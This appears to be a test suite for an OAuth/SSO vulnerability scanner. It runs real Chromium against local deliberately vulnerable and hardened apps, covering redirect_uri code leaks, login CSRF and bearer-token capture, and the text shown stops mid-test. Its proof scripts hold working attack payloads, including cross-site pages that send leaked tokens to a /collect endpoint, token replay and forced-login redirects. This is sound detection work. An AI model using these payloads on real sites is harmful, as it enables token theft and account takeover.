/**
 * Real-Chromium Mode 2 `browser_sso` end-to-end loopback: drives `kovo.crossSite(routes?)` through a real
 * `CodingProveHost` and settles each round through `prove-cross-site-sso.ts` -> the untouched kernel
 * `evaluateBrowserSso`.
 *
 * 3A `sso_credential_leak`: the vulnerable twin (unvalidated `redirect_uri`, public client) leaks the authorization
 * code to the virtual cross-site origin and the code redeems anonymously (form parameters only, no client
 * credential) into the victim's host-minted canary -> confirms. Clean twins never confirm (0.0% FP): a registered
 * `redirect_uri` allow-list (no code ever reaches the cross-site origin) and a confidential client (anonymous
 * redemption without `client_secret` discloses nothing).
 *
 * 3B `sso_login_csrf`: the vulnerable twin's callback logs any browser into the account that minted the code
 * (no `state` binding) -> a fresh unauthenticated victim context reads back the attacker canary, while the isolated
 * tampered-callback control stays signed out -> confirms. The clean twin binds `state` to the pre-login cookie the
 * initiating browser received, so the victim's cross-site callback is refused -> never confirms.
 *
 * 3A bearer redemption: a `#fragment` / isolated-world `postMessage` token captured cross-site is registered with the
 * REAL run broker before each anonymous dispatch, so `anon.fetch` presenting it as `Authorization: Bearer` is admitted;
 * an unregistered token, a leaked vault credential and a non-`browser_sso` round stay `forbidden_header`.
 */
import assert from 'node:assert/strict'
import { randomBytes } from 'node:crypto'
import http from 'node:http'
import type { AddressInfo } from 'node:net'
import { after, before, describe, test } from 'node:test'
import { openCrossSiteLiveOrigin } from '../src/server/boundary/browser/cross-site-browser-session.ts'
import {
  buildPlaywrightChromiumLaunchOptions,
  launchPlaywrightChromium,
} from '../src/server/boundary/browser/launch.ts'
import type { PersonaCookieRecord } from '../src/server/boundary/custody/vault-bundle.ts'
import {
  disposePrincipalCustodyStore,
  getOrCreatePrincipalCustodyStore,
} from '../src/server/boundary/custody/principal.ts'
import type { ResolvedPersona } from '../src/server/boundary/custody/vault.ts'
import { REDEEMED_TOKEN_ADMITTED_EVENT } from '../src/server/boundary/transport/broker-redeemed-tokens.ts'
import { responseWireRequestAttestationOf } from '../src/server/boundary/transport/broker-response-custody.ts'
import type { BrokerHttpRequest, Grant } from '../src/server/boundary/transport/broker.ts'
import { roundSessionBrokerHandle } from '../src/server/broker-session-isolation.ts'
import { createCodingProveHost } from '../src/server/verify/coding-prove/index.ts'
import type { ProveBrowserBinding } from '../src/server/verify/coding-prove/prove-host-core.ts'
import type { ProveRedeemedTokenPort } from '../src/server/verify/coding-prove/prove-redeemed-token-custody.ts'
import { consoleNotesOf } from './helpers/console-notes.ts'
import { attestedPersonas, proveHostTestPorts } from './helpers/prove-host-test-ports.ts'
import { SealedRunBroker } from './helpers/sealed-run-broker.ts'

const SESSION = 'principal-a-session-0123456789abcdef'
const PRINCIPAL_A = 'principal_a'
const CLIENT_SECRET = 'confidential-client-secret-0123456789'

interface Defenses {
  /** Authorization endpoint only redirects to the registered callback. */
  readonly registeredRedirectOnly: boolean
  /** Token endpoint requires `client_secret` (confidential client). */
  readonly confidentialClient: boolean
  /** SSO callback requires `state` to match the `oauth_state` cookie set on the initiating browser. */
  readonly stateBoundToBrowser: boolean
}

/** What the token endpoint answers: the profile itself, or an access token `/api/profile` is read with. */
type TokenAnswer = 'profile' | 'access_token'

const NO_DEFENSES: Defenses = {
  registeredRedirectOnly: false,
  confidentialClient: false,
  stateBoundToBrowser: false,
}

interface App {
  readonly origin: string
  readonly redeemed: { count: number }
  close(): Promise<void>
}

const mint = (): string => randomBytes(16).toString('hex')

function cookieOf(req: http.IncomingMessage, name: string): string | null {
  for (const piece of (req.headers.cookie ?? '').split(';')) {
    const eq = piece.indexOf('=')
    if (eq > 0 && piece.slice(0, eq).trim() === name) return piece.slice(eq + 1).trim()
  }
  return null
}

async function startApp(
  defenses: Defenses,
  tokenAnswer: TokenAnswer = 'profile',
  preferenceCookie = false,
): Promise<App> {
  const notes = new Map<string, string>()
  const sessions = new Map<string, string>([[SESSION, PRINCIPAL_A]])
  const authCodes = new Map<string, string>()
  const accessTokens = new Map<string, string>()
  const ssoCodes = new Map<string, { user: string; state: string }>()
  const redeemed = { count: 0 }
  let origin = ''
  const server = http.createServer((req, res) => {
    let body = ''
    req.on('data', c => (body += c))
    req.on('end', () => {
      const url = new URL(req.url ?? '/', origin)
      const sid = cookieOf(req, 'sid')
      const user = sid === null ? undefined : sessions.get(sid)
      const html = (status: number, text: string, headers: Record<string, string> = {}) =>
        void res
          .writeHead(status, { 'content-type': 'text/html; charset=utf-8', ...headers })
          .end(`<!doctype html><main>${text}</main>`)
      const json = (status: number, value: unknown) =>
        void res
          .writeHead(status, { 'content-type': 'application/json' })
          .end(JSON.stringify(value))

      if (req.method === 'POST' && url.pathname === '/profile/note') {
        if (user === undefined) return json(401, { error: 'unauthenticated' })
        const note = (JSON.parse(body || '{}') as { note?: unknown }).note
        notes.set(user, typeof note === 'string' ? note : '')
        return json(200, { ok: true })
      }
      if (req.method === 'GET' && url.pathname === '/oauth/authorize') {
        if (user === undefined) return html(401, 'sign in first')
        const redirectUri = url.searchParams.get('redirect_uri') ?? ''
        if (!URL.canParse(redirectUri)) return html(400, 'bad redirect_uri')
        if (defenses.registeredRedirectOnly && redirectUri !== `${origin}/app/callback`) {
          return html(400, 'redirect_uri is not registered for this client')
        }
        const code = mint()
        authCodes.set(code, user)
        const dest = new URL(redirectUri)
        dest.searchParams.set('code', code)
        return void res.writeHead(302, { location: dest.href }).end()
      }
      if (req.method === 'POST' && url.pathname === '/oauth/token') {
        const form = new URLSearchParams(body)
        if (defenses.confidentialClient && form.get('client_secret') !== CLIENT_SECRET) {
          return json(401, { error: 'invalid_client' })
        }
        const owner = authCodes.get(form.get('code') ?? '')
        if (owner === undefined) return json(400, { error: 'invalid_grant' })
        authCodes.delete(form.get('code') ?? '')
        redeemed.count += 1
        if (tokenAnswer === 'access_token') {
          const token = `at_${mint()}`
          accessTokens.set(token, owner)
          return json(200, { access_token: token, token_type: 'Bearer' })
        }
        return json(200, { user: owner, note: notes.get(owner) ?? '' })
      }
      if (req.method === 'GET' && url.pathname === '/api/profile') {
        const bearer = (req.headers.authorization ?? '').replace(/^Bearer /, '')
        const reader = accessTokens.get(bearer)
        if (reader === undefined) return json(401, { error: 'invalid_token' })
        return json(200, { user: reader, note: notes.get(reader) ?? '' })
      }
      if (req.method === 'GET' && url.pathname === '/sso/start') {
        if (user === undefined) return html(401, 'sign in first')
        const code = mint()
        const state = mint()
        ssoCodes.set(code, { user, state })
        return void res
          .writeHead(302, {
            location: `/sso/callback?code=${code}&state=${state}`,
            'set-cookie': `oauth_state=${state}; Path=/sso; HttpOnly; SameSite=Lax`,
          })
          .end()
      }
      if (req.method === 'GET' && url.pathname === '/sso/callback') {
        const code = url.searchParams.get('code') ?? ''
        const grant = ssoCodes.get(code)
        if (grant === undefined) return html(400, 'invalid callback')
        if (defenses.stateBoundToBrowser) {
          const state = url.searchParams.get('state')
          if (state !== grant.state || cookieOf(req, 'oauth_state') !== state) {
            return html(400, 'state mismatch')
          }
        }
        ssoCodes.delete(code)
        const fresh = mint()
        sessions.set(fresh, grant.user)
        return html(200, 'signed in', {
          'set-cookie': `sid=${fresh}; Path=/; HttpOnly; SameSite=Lax`,
        })
      }
      if (req.method === 'GET' && url.pathname === '/account') {
        if (preferenceCookie && cookieOf(req, 'pref') === null)
          return html(200, '<p id="who">signed out</p>', {
            'set-cookie': `pref=${mint()}; Path=/; SameSite=Lax`,
          })
        if (user === undefined) return html(200, '<p id="who">signed out</p>')
        return html(200, `<p id="who">${user}</p><p id="note">${notes.get(user) ?? ''}</p>`)
      }
      html(404, 'not found')
    })
  })
  await new Promise<void>(r => server.listen(0, '127.0.0.1', () => r()))
  origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`
  return {
    origin,
    redeemed,
    close: () =>
      new Promise<void>(r => {
        server.closeAllConnections()
        server.close(() => r())
      }),
  }
}

function grantFor(origin: string): Grant {
  const cookie: PersonaCookieRecord = {
    name: 'sid',
    value: SESSION,
    domain: '127.0.0.1',
    path: '/',
    secure: true,
    httpOnly: true,
    sameSite: 'Lax',
    issuedSameSite: 'Lax',
  }
  const session = {
    headerType: 'cookie',
    value: '',
    adapterUsed: 'test',
    bundle: { cookies: [cookie] },
  }
  return {
    tier: 1,
    canRead: (o: string) => o === origin,
    audit: () => undefined,
    personas: new Map([
      [PRINCIPAL_A, { authKind: 'login', secret: '', originAllowlist: [], session }],
    ]),
  } as unknown as Grant
}

function hostFor(app: App) {
  const grant = grantFor(app.origin)
  const unused = async () => {
    throw new Error('unused in cross-site SSO test')
  }
  const browserPort: ProveBrowserBinding = {
    kind: 'bound',
    forRound: () => ({ visitPage: unused, runSession: unused, openLivePage: unused }),
    crossOriginRead: { kind: 'unavailable', reason: 'test_unused' },
    crossSite: {
      kind: 'bound',
      open: req => openCrossSiteLiveOrigin({ ...req, upstreams: new Map() }, grant, () => []),
    },
  }
  return createCodingProveHost({
    ...proveHostTestPorts(),
    runId: 'cross-site-sso',
    targetOrigin: app.origin,
    browserPort,
    personas: attestedPersonas([
      { id: PRINCIPAL_A, tenant: 't-a', role: 'member', authenticated: true, routingHeaders: {} },
    ]),
    send: async (persona, req) => {
      const headers: Record<string, string> = { ...(req.headers ?? {}) }
      if (persona === PRINCIPAL_A) headers['cookie'] = `sid=${SESSION}`
      const res = await fetch(req.url, {
        method: req.method,
        headers,
        body: req.body,
        redirect: 'manual',
      })
      // Broker header custody (production: `gateway-http1.ts` counts raw `Location` lines).
      const locationCount = res.headers.get('location') === null ? 0 : 1
      return {
        status: res.status,
        headers: Object.fromEntries(res.headers.entries()),
        body: await res.text(),
        headerCustody: { locationCount, headerTruncated: false },
        // Wire-request custody (production: `live-egress.ts`): the header names this transport added on the wire.
        ...responseWireRequestAttestationOf(req.headers ?? {}, {}, { reqHeaders: headers }),
      }
    },
  })
}

/** 3A: the same script runs against every twin (it never assumes the code reached the cross-site origin). */
const credentialLeakScript = (baselineRead: string, followUp: string): string => `
  const { owner, anon } = kovo.users
  if (!owner) throw new Error('needs an authenticated user')
  const canary = kovo.mint('victimCanary')
  await owner.fetch('/profile/note', { method: 'POST', json: { note: canary } })
  const xs = await kovo.crossSite()
  const redirectUri = \`\${xs.origin}/cb\`
  await anon.fetch('/oauth/token', {
    method: 'POST',
    form: { grant_type: 'authorization_code', redirect_uri: redirectUri },
  })
  ${baselineRead}
  const page = await xs.newPage(owner)
  await page.goto(\`\${kovo.origin}/oauth/authorize?client_id=app&redirect_uri=\${encodeURIComponent(redirectUri)}\`)
  await page.close()
  const cb = xs.requests().find(r => r.path === '/cb')
  console.log('leaked', cb ? 'yes' : 'no')
  const redeemed = await anon.fetch('/oauth/token', {
    method: 'POST',
    form: {
      grant_type: 'authorization_code',
      redirect_uri: redirectUri,
      code: cb?.query.code ?? 'no-code-reached-the-cross-site-origin',
    },
  })
  ${followUp}
`

/** 3B: attacker mints its own callback, a fresh victim context receives it cross-site, a third context is the control. */
const loginCsrfScript = (visits: number): string => `
  const { owner, anon } = kovo.users
  if (!owner) throw new Error('needs an authenticated user')
  const canary = kovo.mint('victimCanary')
  await owner.fetch('/profile/note', { method: 'POST', json: { note: canary } })
  const start = await owner.fetch('/sso/start')
  const rawLoc = start.headers.get('location')
  if (!rawLoc) throw new Error('expected SSO callback redirect')
  const callbackUrl = new URL(rawLoc, kovo.origin).href
  const tamperedUrl = callbackUrl.replace(/code=[^&]+/, 'code=tampered-invalid-code')
  const xs = await kovo.crossSite({
    '/login-victim': \`<script>location.assign(\${JSON.stringify(callbackUrl)})</script>\`,
    '/login-control': \`<script>location.assign(\${JSON.stringify(tamperedUrl)})</script>\`,
  })
  const victim = await xs.newPage(anon)
  for (let i = 0; i < ${visits}; i++) await victim.goto(\`\${kovo.origin}/account\`)
  await victim.goto(\`\${xs.origin}/login-victim\`)
  await victim.waitForURL(u => u.origin === kovo.origin)
  await victim.goto(\`\${kovo.origin}/account\`)
  console.log('victim', await victim.locator('#who').textContent())
  await victim.close()
  const control = await xs.newPage(anon)
  await control.goto(\`\${xs.origin}/login-control\`)
  await control.waitForURL(u => u.origin === kovo.origin)
  await control.goto(\`\${kovo.origin}/account\`)
  await control.close()
`

const CREDENTIAL_LEAK_SCRIPT = credentialLeakScript('', '')
/** 3A one hop later: the redeemed token, not the redemption's own answer, opens the private profile. */
const DERIVED_LEAK_SCRIPT = credentialLeakScript(
  "await anon.fetch('/api/profile')",
  `const { access_token } = await redeemed.json()
  await anon.fetch('/api/profile', {
    headers: access_token ? { authorization: 'Bearer ' + access_token } : {},
  })`,
)
const LOGIN_CSRF_SCRIPT = loginCsrfScript(1)
/** 3B where the first visit sets a preference cookie: the readback that presents it is the second one. */
const PREFERENCE_SCRIPT = loginCsrfScript(2)

let chromiumGap: string | null = null
before(async () => {
  try {
    const browser = await launchPlaywrightChromium<{ close(): Promise<void> }>(
      buildPlaywrightChromiumLaunchOptions({ env: process.env }),
    )
    await browser.close()
  } catch (err) {
    chromiumGap = `no Playwright Chromium on this node: ${err instanceof Error ? err.message : String(err)}`
  }
})

describe('browser_sso live settlement (real Chromium)', () => {
  const apps: App[] = []
  after(async () => {
    for (const app of apps) await app.close()
  })

  async function run(
    defenses: Defenses,
    oracle: string,
    script: string,
    tokenAnswer: TokenAnswer = 'profile',
    preferenceCookie = false,
  ) {
    const app = await startApp(defenses, tokenAnswer, preferenceCookie)
    apps.push(app)
    const result = await hostFor(app).runProofScript({ oracle, script })
    return { app, result }
  }

  test('3A vulnerable: unvalidated redirect_uri leaks the code cross-site and it redeems anonymously', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const { app, result } = await run(NO_DEFENSES, 'sso_credential_leak', CREDENTIAL_LEAK_SCRIPT)
    assert.equal(result.confirmed, true, JSON.stringify(result, null, 2))
    assert.match(JSON.stringify(result.receipt), /"vulnClass":"sso_credential_leak"/)
    assert.ok(app.redeemed.count > 0, 'the leaked code really redeemed')
  })

  test('3A vulnerable: the leaked code redeems into an access token that reads the profile', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const { result } = await run(
      NO_DEFENSES,
      'sso_credential_leak',
      DERIVED_LEAK_SCRIPT,
      'access_token',
    )
    assert.equal(result.confirmed, true, JSON.stringify(result, null, 2))
  })

  test('3A clean twins one hop later: registered redirect_uri, confidential client (0 FP)', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    for (const defense of ['registeredRedirectOnly', 'confidentialClient'] as const) {
      const defenses = { ...NO_DEFENSES, [defense]: true }
      const { app, result } = await run(
        defenses,
        'sso_credential_leak',
        DERIVED_LEAK_SCRIPT,
        'access_token',
      )
      assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
      assert.equal(app.redeemed.count, 0)
    }
  })

  test('3B beside a preference cookie set before the callback: confirms, and its state-bound twin does not', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const vulnerable = await run(NO_DEFENSES, 'sso_login_csrf', PREFERENCE_SCRIPT, 'profile', true)
    assert.equal(vulnerable.result.confirmed, true, JSON.stringify(vulnerable.result, null, 2))
    const bound = { ...NO_DEFENSES, stateBoundToBrowser: true }
    const clean = await run(bound, 'sso_login_csrf', PREFERENCE_SCRIPT, 'profile', true)
    assert.equal(clean.result.confirmed, false, JSON.stringify(clean.result, null, 2))
  })

  test('3A clean twin: registered redirect_uri allow-list never leaks the code (0 FP)', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const defenses = { ...NO_DEFENSES, registeredRedirectOnly: true }
    const { app, result } = await run(defenses, 'sso_credential_leak', CREDENTIAL_LEAK_SCRIPT)
    assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
    assert.equal(app.redeemed.count, 0)
  })

  test('3A clean twin: confidential client refuses the anonymous redemption (0 FP)', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const defenses = { ...NO_DEFENSES, confidentialClient: true }
    const { app, result } = await run(defenses, 'sso_credential_leak', CREDENTIAL_LEAK_SCRIPT)
    assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
    assert.match(result.reasonCode ?? '', /sso_redemption_no_disclosure/)
    assert.equal(app.redeemed.count, 0)
  })

  test('3B vulnerable: a callback without state binding logs the victim into the attacker account', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const { result } = await run(NO_DEFENSES, 'sso_login_csrf', LOGIN_CSRF_SCRIPT)
    assert.equal(result.confirmed, true, JSON.stringify(result, null, 2))
    const receipt = JSON.stringify(result.receipt)
    assert.match(receipt, /"vulnClass":"sso_login_csrf"/)
    assert.match(receipt, /"exchangeIds":\["[^"]+"\]/, 'cites the attacker callback mint exchange')
  })

  test('3B clean twin: state bound to the initiating browser refuses the cross-site callback (0 FP)', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const defenses = { ...NO_DEFENSES, stateBoundToBrowser: true }
    const { result } = await run(defenses, 'sso_login_csrf', LOGIN_CSRF_SCRIPT)
    assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
    assert.match(result.reasonCode ?? '', /sso_no_session_swap/)
  })
})

/**
 * 3A bearer redemption (`ProveRedeemedTokenPort`): an implicit / popup OAuth flow hands the victim's access token to
 * the virtual cross-site origin in a redirect `#fragment` or an isolated-world `postMessage`. Before each anonymous
 * dispatch the host registers the trusted callback artifacts with the REAL run broker for exactly `(run, round,
 * origin)`, so `anon.fetch` presenting the captured token as `Authorization: Bearer` is admitted (and the kernel
 * confirms the leak), while a token the cross-site origin never received, or a persona vault credential leaked into
 * the callback, stays `BROKER_DENIED (forbidden_header)`.
 */
const BEARER_RUN = 'cross-site-sso-bearer'

interface BearerDefenses {
  /** The authorization / popup endpoints only deliver to the app's own registered callback origin. */
  readonly registeredRedirectOnly: boolean
  /** The flow hands out the victim's vault session id itself as the access token. */
  readonly tokenIsSessionId: boolean
}

interface BearerApp {
  readonly origin: string
  /** `/api/me` reads authenticated by a presented `Authorization: Bearer` token. */
  readonly bearerReads: { count: number }
  close(): Promise<void>
}

async function startBearerApp(defenses: BearerDefenses): Promise<BearerApp> {
  const notes = new Map<string, string>()
  const sessions = new Map<string, string>([[SESSION, PRINCIPAL_A]])
  const tokens = new Map<string, string>()
  const bearerReads = { count: 0 }
  let origin = ''
  const issue = (user: string): string => {
    const token = defenses.tokenIsSessionId ? SESSION : `at_${mint()}`
    tokens.set(token, user)
    return token
  }
  const server = http.createServer((req, res) => {
    let body = ''
    req.on('data', c => (body += c))
    req.on('end', () => {
      const url = new URL(req.url ?? '/', origin)
      const sid = cookieOf(req, 'sid')
      const user = sid === null ? undefined : sessions.get(sid)
      const html = (status: number, text: string) =>
        void res
          .writeHead(status, { 'content-type': 'text/html; charset=utf-8' })
          .end(`<!doctype html><main>${text}</main>`)
      const json = (status: number, value: unknown) =>
        void res
          .writeHead(status, { 'content-type': 'application/json' })
          .end(JSON.stringify(value))
      const registered = (target: string): boolean =>
        !defenses.registeredRedirectOnly || URL.parse(target)?.origin === origin

      if (req.method === 'POST' && url.pathname === '/profile/note') {
        if (user === undefined) return json(401, { error: 'unauthenticated' })
        const note = (JSON.parse(body || '{}') as { note?: unknown }).note
        notes.set(user, typeof note === 'string' ? note : '')
        return json(200, { ok: true })
      }
      if (req.method === 'GET' && url.pathname === '/oauth/implicit') {
        if (user === undefined) return html(401, 'sign in first')
        const redirectUri = url.searchParams.get('redirect_uri') ?? ''
        if (!URL.canParse(redirectUri) || !registered(redirectUri))
          return html(400, 'redirect_uri is not registered for this client')
        const dest = new URL(redirectUri)
        dest.hash = new URLSearchParams({
          access_token: issue(user),
          token_type: 'bearer',
        }).toString()
        return void res.writeHead(302, { location: dest.href }).end()
      }
      if (req.method === 'GET' && url.pathname === '/oauth/popup') {
        if (user === undefined) return html(401, 'sign in first')
        const targetOrigin = url.searchParams.get('target_origin') ?? ''
        if (!registered(targetOrigin)) return html(400, 'target_origin is not registered')
        const msg = JSON.stringify({ access_token: issue(user), token_type: 'bearer' })
        return html(
          200,
          `<script>window.opener && window.opener.postMessage(${msg}, ${JSON.stringify(targetOrigin)})</script>`,
        )
      }
      if (req.method === 'GET' && url.pathname === '/app/callback') return html(200, 'callback')
      if (req.method === 'POST' && url.pathname === '/oauth/exchange') {
        const owner = tokens.get(new URLSearchParams(body).get('code') ?? '')
        return owner === undefined
          ? json(400, { error: 'invalid_grant' })
          : json(200, { ticket: issue(owner) })
      }
      if (req.method === 'GET' && url.pathname === '/api/me') {
        const auth = req.headers.authorization ?? ''
        const owner = auth.startsWith('Bearer ') ? tokens.get(auth.slice(7)) : undefined
        if (owner === undefined) return json(401, { error: 'unauthenticated' })
        bearerReads.count += 1
        return json(200, { user: owner, note: notes.get(owner) ?? '' })
      }
      html(404, 'not found')
    })
  })
  await new Promise<void>(r => server.listen(0, '127.0.0.1', () => r()))
  origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`
  return {
    origin,
    bearerReads,
    close: () =>
      new Promise<void>(r => {
        server.closeAllConnections()
        server.close(() => r())
      }),
  }
}

/** A real `RequestBroker` carrying every round request (the vault persona's session is its custody). */
function bearerBrokerFor(app: BearerApp) {
  const events: string[] = []
  const storage: NonNullable<Grant['storage']> = {
    insertSecondOrderCanary: () => {
      throw new Error('unused')
    },
    event: (_r: string | null, kind: string) => void events.push(kind),
  }
  const broker = new SealedRunBroker({
    storage,
    resolve: async () => [{ address: '93.184.216.34', family: 4 }],
    transport: async (url, _addr, signal, req) => {
      const res = await fetch(url.href, {
        method: req?.method ?? 'GET',
        headers: req?.headers ?? {},
        ...(req?.body !== undefined ? { body: req.body.toString() } : {}),
        redirect: 'manual',
        signal,
      })
      return {
        status: res.status,
        headers: Object.fromEntries(res.headers.entries()),
        body: await res.text(),
      }
    },
  })
  const persona = {
    id: PRINCIPAL_A,
    handle: PRINCIPAL_A,
    roleLabel: 'member',
    originAllowlist: [app.origin],
    authKind: 'cookie',
    secret: `sid=${SESSION}`,
    canaryMarkers: [],
  } as unknown as ResolvedPersona
  const grant: Grant = {
    origin: app.origin,
    tier: 2,
    // The loopback app is a local lab target (`KOVO_ALLOW_LOCAL_LAB=1` is set for this suite only).
    allowLocalLab: true,
    maxRpsPerOrigin: 100,
    canRead: o => o === app.origin,
    audit: () => {},
    personas: new Map([[PRINCIPAL_A, persona]]),
    storage,
  }
  // Production run composition registers every vault persona into the run's principal custody (`execution-grants.ts`).
  getOrCreatePrincipalCustodyStore(BEARER_RUN).registerPersona(persona)
  const redeemedTokens: ProveRedeemedTokenPort = {
    kind: 'bound',
    register: (session, origin, digests) =>
      broker.registerRedeemedTokenDigests(
        { runId: BEARER_RUN, round: roundSessionBrokerHandle(session), origin },
        digests,
      ),
  }
  return { broker, grant, events, redeemedTokens }
}

function bearerHostFor(app: BearerApp, counters: string[]) {
  const browserGrant = grantFor(app.origin)
  const { broker, grant, events, redeemedTokens } = bearerBrokerFor(app)
  const unused = async () => {
    throw new Error('unused in cross-site SSO bearer test')
  }
  const browserPort: ProveBrowserBinding = {
    kind: 'bound',
    forRound: () => ({ visitPage: unused, runSession: unused, openLivePage: unused }),
    crossOriginRead: { kind: 'unavailable', reason: 'test_unused' },
    crossSite: {
      kind: 'bound',
      open: req =>
        openCrossSiteLiveOrigin({ ...req, upstreams: new Map() }, browserGrant, () => []),
    },
  }
  const host = createCodingProveHost({
    ...proveHostTestPorts(),
    runId: BEARER_RUN,
    targetOrigin: app.origin,
    browserPort,
    redeemedTokens,
    onCounter: name => void counters.push(name),
    personas: attestedPersonas([
      { id: PRINCIPAL_A, tenant: 't-a', role: 'member', authenticated: true, routingHeaders: {} },
    ]),
    // Every persona rides the run broker (it registers the vault persona's session as run custody on first use).
    send: async (persona, req, signal) => {
      const url = new URL(req.url)
      const callerHeaders = { ...(req.headers ?? {}) }
      const brokerReq: BrokerHttpRequest = {
        hopCustody: 'host_choreography',
        egress: { plane: 'script_http', roundId: null },
        origin: url.origin,
        method: req.method as BrokerHttpRequest['method'],
        pathAndQuery: `${url.pathname}${url.search}`,
        runId: BEARER_RUN,
        ...(persona === PRINCIPAL_A ? { persona: PRINCIPAL_A } : {}),
        ...(req.session !== undefined ? { session: roundSessionBrokerHandle(req.session) } : {}),
        headers: callerHeaders,
        ...(req.body !== undefined ? { body: req.body } : {}),
      }
      const ex = await broker.executeHttp(brokerReq, grant, signal)
      return {
        status: ex.status,
        headers: ex.respHeaders,
        body: ex.body,
        headerCustody: { locationCount: ex.locationCount ?? 0, headerTruncated: false },
        // The broker's wire-request attestation, projected exactly as production `live-egress.ts` forwards it.
        ...responseWireRequestAttestationOf(callerHeaders, brokerReq, ex),
      }
    },
  })
  return { host, broker, events }
}

/** `#fragment` delivery: the implicit flow redirects the victim's browser to the cross-site origin with the token. */
const FRAGMENT_BEARER_SCRIPT = `
  const { owner, anon } = kovo.users
  if (!owner) throw new Error('needs an authenticated user')
  const canary = kovo.mint('victimCanary')
  await owner.fetch('/profile/note', { method: 'POST', json: { note: canary } })
  const xs = await kovo.crossSite({
    '/cb': "<script>fetch('/collect?' + location.hash.slice(1))</script>",
  })
  await anon.fetch('/api/me')
  const page = await xs.newPage(owner)
  await page.goto(\`\${kovo.origin}/oauth/implicit?redirect_uri=\${encodeURIComponent(xs.origin + '/cb')}\`)
  const collected = await xs.waitForRequest('/collect', { timeout: 3000 }).catch(() => null)
  await page.close()
  const token = collected?.query.access_token
  console.log('leaked', token ? 'yes' : 'no')
  const present = kovo.args.present === 'forged' ? 'at_forged_never_delivered_0123456789' : token
  if (!present) return
  try {
    const me = await anon.fetch('/api/me', { headers: { Authorization: \`Bearer \${present}\` } })
    console.log('redeemed', String(me.status))
  } catch (err) {
    console.log('redeemed', String(err && err.message))
  }
`

/** Isolated-world `postMessage` delivery: a popup on the app posts the token back to its cross-site opener. */
const POSTMESSAGE_BEARER_SCRIPT = `
  const { owner, anon } = kovo.users
  if (!owner) throw new Error('needs an authenticated user')
  const canary = kovo.mint('victimCanary')
  await owner.fetch('/profile/note', { method: 'POST', json: { note: canary } })
  const xs = await kovo.crossSite(xsOrigin => ({
    '/opener': \`<script>
      addEventListener('message', e => fetch('/collect?access_token=' + encodeURIComponent(e.data.access_token)))
      window.open(\${JSON.stringify(kovo.origin)} + '/oauth/popup?target_origin=' + encodeURIComponent(\${JSON.stringify(xsOrigin)}))
    </script>\`,
  }))
  await anon.fetch('/api/me')
  const page = await xs.newPage(owner)
  await page.goto(\`\${xs.origin}/opener\`)
  const collected = await xs.waitForRequest('/collect', { timeout: 3000 }).catch(() => null)
  await page.close()
  const token = collected?.query.access_token
  console.log('leaked', token ? 'yes' : 'no')
  if (!token) return
  try {
    const me = await anon.fetch('/api/me', { headers: { Authorization: \`Bearer \${token}\` } })
    console.log('redeemed', String(me.status))
  } catch (err) {
    console.log('redeemed', String(err && err.message))
  }
`

/**
 * The captured value is exchanged for a second token, and that one reads the profile. The broker redacts a value under a
 * credential-named JSON key (`access_token`) before the script sees it, so this app names its token `ticket`.
 */
const EXCHANGED_BEARER_SCRIPT = `
  const { owner, anon } = kovo.users
  if (!owner) throw new Error('needs an authenticated user')
  const canary = kovo.mint('victimCanary')
  await owner.fetch('/profile/note', { method: 'POST', json: { note: canary } })
  const xs = await kovo.crossSite({
    '/cb': "<script>fetch('/collect?' + location.hash.slice(1))</script>",
  })
  await anon.fetch('/oauth/exchange', { method: 'POST', form: { grant_type: 'authorization_code' } })
  await anon.fetch('/api/me')
  const page = await xs.newPage(owner)
  await page.goto(\`\${kovo.origin}/oauth/implicit?redirect_uri=\${encodeURIComponent(xs.origin + '/cb')}\`)
  const collected = await xs.waitForRequest('/collect', { timeout: 3000 })
  await page.close()
  const redeemed = await anon.fetch('/oauth/exchange', {
    method: 'POST',
    form: { grant_type: 'authorization_code', code: collected.query.access_token },
  })
  const { ticket } = await redeemed.json()
  await anon.fetch('/api/me', { headers: { Authorization: \`Bearer \${ticket}\` } })
`

describe('browser_sso 3A bearer redemption through the real run broker (real Chromium)', () => {
  const apps: BearerApp[] = []
  const priorLocalLab = process.env.KOVO_ALLOW_LOCAL_LAB
  before(() => void (process.env.KOVO_ALLOW_LOCAL_LAB = '1'))
  after(async () => {
    if (priorLocalLab === undefined) delete process.env.KOVO_ALLOW_LOCAL_LAB
    else process.env.KOVO_ALLOW_LOCAL_LAB = priorLocalLab
    for (const app of apps) await app.close()
  })

  async function run(
    defenses: BearerDefenses,
    script: string,
    opts: { readonly args?: Record<string, string>; readonly oracle?: string } = {},
  ) {
    const app = await startBearerApp(defenses)
    apps.push(app)
    const counters: string[] = []
    const { host, broker, events } = bearerHostFor(app, counters)
    try {
      const oracle = opts.oracle ?? 'sso_credential_leak'
      const result = await host.runProofScript({ oracle, script, args: opts.args ?? {} })
      const admitted = events.filter(e => e === REDEEMED_TOKEN_ADMITTED_EVENT).length
      return { app, result, counters, admitted, notes: consoleNotesOf(result) }
    } finally {
      broker.closeTransport()
      disposePrincipalCustodyStore(BEARER_RUN)
    }
  }

  const BEARER_NO_DEFENSES: BearerDefenses = {
    registeredRedirectOnly: false,
    tokenIsSessionId: false,
  }
  const DENIED = /Header "Authorization" cannot be set directly/

  // `evaluateBrowserSso` accepts the redemption's one `authorization` line when it is exactly `Bearer <artifact>`
  // (RFC 6750 §2.1) as the 3A artifact carrier, so the admitted bearer redemption confirms the leak (a confirmed
  // outcome carries no console notes: the app's bearer read count and the broker admission are the wire witnesses).
  // A confirmation runs both proof rounds, so each round redeems and admits the captured bearer exactly once.
  const assertAdmittedBearer = (out: Awaited<ReturnType<typeof run>>): void => {
    const dump = JSON.stringify(out.result, null, 2)
    assert.equal(out.result.confirmed, true, dump)
    assert.equal(
      out.app.bearerReads.count,
      2,
      'the captured token really authenticated one anonymous read per round',
    )
    assert.equal(
      out.admitted,
      2,
      'the run broker admitted exactly the captured bearer once per round',
    )
